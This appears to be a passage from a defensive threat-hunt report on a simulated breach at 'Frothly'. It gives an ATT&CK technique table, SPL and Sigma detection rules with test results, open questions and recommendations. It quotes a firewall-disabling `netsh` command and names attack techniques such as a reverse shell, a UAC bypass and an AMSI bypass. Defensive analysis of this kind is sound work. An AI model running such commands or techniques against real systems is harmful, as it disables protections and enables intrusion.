| Initial Access | T1078.004 Valid Accounts: Cloud Accounts | Sign-ins to bgist and fyodor from `104.207.83.63`, MFA not required |
| Initial Access | T1566.001 Spearphishing Attachment (blocked) | Macro email, attachment stripped |
| Lateral Movement | T1534 Internal Spearphishing | Lure email from bgist to `allhands@` |
| Execution | T1204.002 User Execution: Malicious File | Users opened the `.lnk` |
| Execution | T1059.001 PowerShell | Empire stager and agent |
| Execution | T1047 Windows Management Instrumentation | PowerShell launched by `WmiPrvSE.exe` as SYSTEM (purpose open) |
| Defense Evasion | T1036 / T1036.005 Masquerading | `.lnk` as photos; `iexeplorer.exe`; `tomcat7`; `svcvnc` |
| Defense Evasion | T1027 Obfuscated Files or Information | Base64 `-enc` payloads |
| Defense Evasion | T1562.001 Impair Defenses | Script block logging disabled; AMSI bypass |
| Defense Evasion | T1562.004 Disable or Modify System Firewall | `netsh advfirewall set allprofiles state off` |
| Defense Evasion | T1112 Modify Registry | Payloads stored in registry values |
| Command and Control | T1071.001 Web Protocols | Empire over HTTPS to `45.77.53.176:443` |
| Command and Control | T1095 Non-Application Layer Protocol | `nc` reverse shell to port 8088 |
| Command and Control | T1105 Ingress Tool Transfer | `colonel` uploaded to hoth |
| Discovery | T1033 System Owner/User Discovery | `whoami`, `whoami /groups` |
| Discovery | T1049 System Network Connections Discovery | `netstat -nao` |
| Discovery | T1124 System Time Discovery | `wmic os get LocalDateTime` |
| Discovery | T1046 Network Service Discovery | `hdoor.exe` subnet scan |
| Privilege Escalation | T1548.002 Bypass User Account Control | `fodhelper.exe` |
| Privilege Escalation | T1068 Exploitation for Privilege Escalation (inferred) | `colonel.c` compiled; uid 111 → uid 0 |
| Persistence | T1136.001 Create Account: Local Account | `svcvnc`, `tomcat7` |
| Persistence | T1098 Account Manipulation | `svcvnc` added to Administrators |
| Persistence | T1053.005 Scheduled Task | `Updater` |
| Persistence | T1098.002 Additional Email Delegate Permissions | Mailbox and send-as permissions on ghoppy |
| Lateral Movement | T1210 Exploitation of Remote Services | Struts 2 exploit against hoth |
| Collection | T1114.002 Remote Email Collection | `New-MailboxSearch` |

## 8. Detection rules

Written from this hunt's findings. SPL in [`detections/spl/`](./detections/spl/), Sigma in [`detections/sigma/`](./detections/sigma/).

| Rule | Catches | Data source |
|---|---|---|
| Impossible travel | One account signing in from two cities within an hour | Azure AD sign-ins |
| Impossible travel v2 (tuned) | The same, but only when the sign-in succeeded without MFA from a device the account hadn't used before | Azure AD sign-ins |
| PowerShell launched by `browser_broker.exe` | A downloaded file running a script | Sysmon Event ID 1 |
| `fodhelper.exe` launching a child process | UAC bypass | Sysmon Event ID 1 |
| Anonymous sharing link created | Files exposed to anyone with the link | O365 activity |
| Firewall disabled with `netsh` | Defence evasion | Sysmon Event ID 1 (Sigma) |

In production, the anonymous-link rule would compare the IP against the user's usual IPs over the past 30 days instead of alerting on every link.

<!-- include: detections/spl/impossible-travel.spl | Impossible travel (SPL) -->
<!-- include: detections/spl/impossible-travel-v2.spl | Impossible travel v2, tuned (SPL) -->
<!-- include: detections/spl/powershell-from-browser-broker.spl | PowerShell launched by browser_broker.exe (SPL) -->
<!-- include: detections/spl/fodhelper-uac-bypass.spl | UAC bypass through fodhelper.exe (SPL) -->
<!-- include: detections/spl/o365-anonymous-link-created.spl | Anonymous sharing link created (SPL) -->
<!-- include: detections/sigma/proc_creation_win_browser_broker_child_powershell.yml | PowerShell launched by Edge browser broker (Sigma) -->
<!-- include: detections/sigma/proc_creation_win_fodhelper_child_process.yml | Child process of fodhelper.exe (Sigma) -->
<!-- include: detections/sigma/proc_creation_win_netsh_firewall_disabled.yml | Windows Firewall disabled with netsh (Sigma) -->
### Testing the rules on this data

![Impossible-travel rule: 14 results](./images/32-detection-impossible-travel.png)

**Observed:** the impossible-travel rule returned 14 results. The bgist Denver → Hong Kong pair (0.9 minutes) is the true positive. Fyodor's account moves from Hong Kong (the attacker's IP) to Clarkson Village (`199.66.91.253`) 4.3 minutes later, then between several other towns through the afternoon. Most other results are neighbouring cities (San Francisco → Santa Clara) or likely mobile and VPN addresses.

**Inferred:** as written, the rule is too noisy for production. It needs a speed check (distance between the two locations from `iplocation` latitude and longitude, divided by the time between sign-ins, alerting above airliner speed) and an allowlist for known VPN and mobile ranges.

### Tuning the impossible-travel rule (v2)

Following a reviewers feedback, v2 adds conditions: the distant sign-in succeeded **without MFA**, from a **device the account hadn't used before** (`deviceInformation`). In production it would also skip IPs on an allowlist of VPN and company egress addresses; this dataset has no such list.

![Impossible-travel v2: 6 results, with the Denver → Hong Kong sign-in still firing](./images/34-detection-impossible-travel-v2.png)

**Observed:** v2 returns 6 results instead of 14, and the bgist Denver → Hong Kong sign-in (0.9 minutes, device `;;aBrowser 3.5;`) still fires. Fyodor's Hong Kong → Clarkson Village move remains too. The other four (bstoll, ghoppy and two later fyodor moves) would need triage. One fyodor result is 0.0 minutes apart between two towns, which points to IP geolocation error rather than travel.

**Inferred:** the remaining noise is mostly mobile and residential IPs, which the allowlist and a speed check would cut further. "First device seen" is measured here within a single day of data; in production it would use a 30-day baseline.

![fodhelper rule: two results, both at High integrity on FYODOR-L](./images/33-detection-fodhelper.png)

**Observed:** the `fodhelper.exe` rule returned exactly two results, at 11:07:06 and 12:32:12 on FYODOR-L, both true positives.

## 9. Open questions

1. Do other Frothly staff sign in from `157.97.121.5` or `157.97.121.132`?
2. How did the attacker get Bruce's password, and an (expired) password for klagerfield? Who disabled Bruce's account?
3. Who removed `tomcat7` from hoth between 13:48 and 15:33, and how?
4. Where was `HKLM\Software\Microsoft\Network\debug` written, and when?
5. What did the SYSTEM PowerShell launched by `WmiPrvSE.exe` at 11:15:27 run?
6. How `iexeplorer.exe` and `hdoor.exe` reached FYODOR-L.
7. Did BSTOLL-L's stager connect out? What happened on ABUNGST-L after its stager ran?
8. Do the five hosts with no execution evidence send Sysmon data? What do their Symantec records show?
9. Who or what is `ubuntu@ec2-52-38-112-145…`? (Not a Frothly host in CloudTrail or the inventory.)
10. Parameters of the transport rule, role group change and `Set-Mailbox`; what `New-MailboxSearch` searched for.
11. Confirm `199.66.91.253` as attacker infrastructure. Who are `107.77.213.96` and `2a01:111:f100:1002::4134:c440`? What is in `blargh.tgz`?
12. Did `colonelnew` run? What did uid 1000 do on hoth at 14:33:54?
13. Which way did the 1.15 MB on the port-8088 connection go? Confirm that `192.168.8.103` is FYODOR-L after address translation.
14. L01 (`putty.exe` on 3 hosts): confirm users and destinations.
15. The single event dated 2019-09-19.

## 10. Lessons learned

- **An Event ID only means something within its channel.** `EventCode=1` is process creation in Sysmon but a time change in the System log. Filter on `source` along with the ID.
- **Add-ons can rename sourcetypes at search time.** `tstats` (index-time) and normal searches (search-time) can disagree about the same data.
- **Know your display time zone.** This Splunk instance shows UTC+1; the raw UTC fields are an hour earlier.
- **Filter in the base search, not with `where`.** It's faster, and `where` compares text case-sensitively.
- **`stats … by _time` defeats `earliest()` and `latest()`.** Group only by what you're profiling.
- **Centrally forwarded logs carry the forwarder's name in `host`.** Every Symantec event showed `SEPM`.
- **A command sent isn't a command run.** The exploit commands on FYODOR-L showed intent; only hoth's osquery data showed they ran, as which user, and that the first `useradd` needed repeating as root.
- **A User-Agent is a claim.** The Red Star OS string conflicts with the Hong Kong sign-in location.
- **Absence of evidence depends on visibility.** No LSASS-access events and unconfirmed failed-login collection mean "not seen," not "didn't happen."
- **Check every source's clock.** hoth's account inventory ran an hour behind its own syslog. Lining up the `useradd` log entry with the inventory snapshot exposed it; before that, the account appeared to exist 40 minutes before the attack began.
- **Test every detection against real data.** The impossible-travel rule caught the attack but also fired on neighbouring cities and mobile IPs.
- **Investigate one host in depth, then sweep the others for what you found.**

## 11. Recommendations

- Require MFA on every O365 sign-in, not only for some applications or conditions: the attacker's sign-ins fell outside MFA on accounts that were prompted at other times. Add sign-in risk policies (impossible travel, unfamiliar location).
- Restrict or alert on anonymous (anyone-with-the-link) sharing in OneDrive and SharePoint, especially for shortcut and executable file types.
- Block `.lnk` and other executable file types from browser downloads, and alert on browser processes launching script interpreters.
- Alert on auto-elevating binaries (`fodhelper.exe`) launching child processes, new local admin accounts, SYSTEM scheduled tasks, firewall changes and PowerShell launched by `WmiPrvSE.exe`.
- Patch and segment internal web applications (Apache Struts 2); restrict outbound connections from servers to the internet.
- Add Sysmon process-access (Event ID 10) collection for LSASS to close the credential-theft visibility gap.

## Repository contents

| Path | Contents |
|---|---|
| `images/` | Screenshots |
| `queries/` | SPL used during the hunt, by phase |
| `detections/spl/`, `detections/sigma/` | Detection rules |
| `data-inventory/` | Sourcetype and host exports |
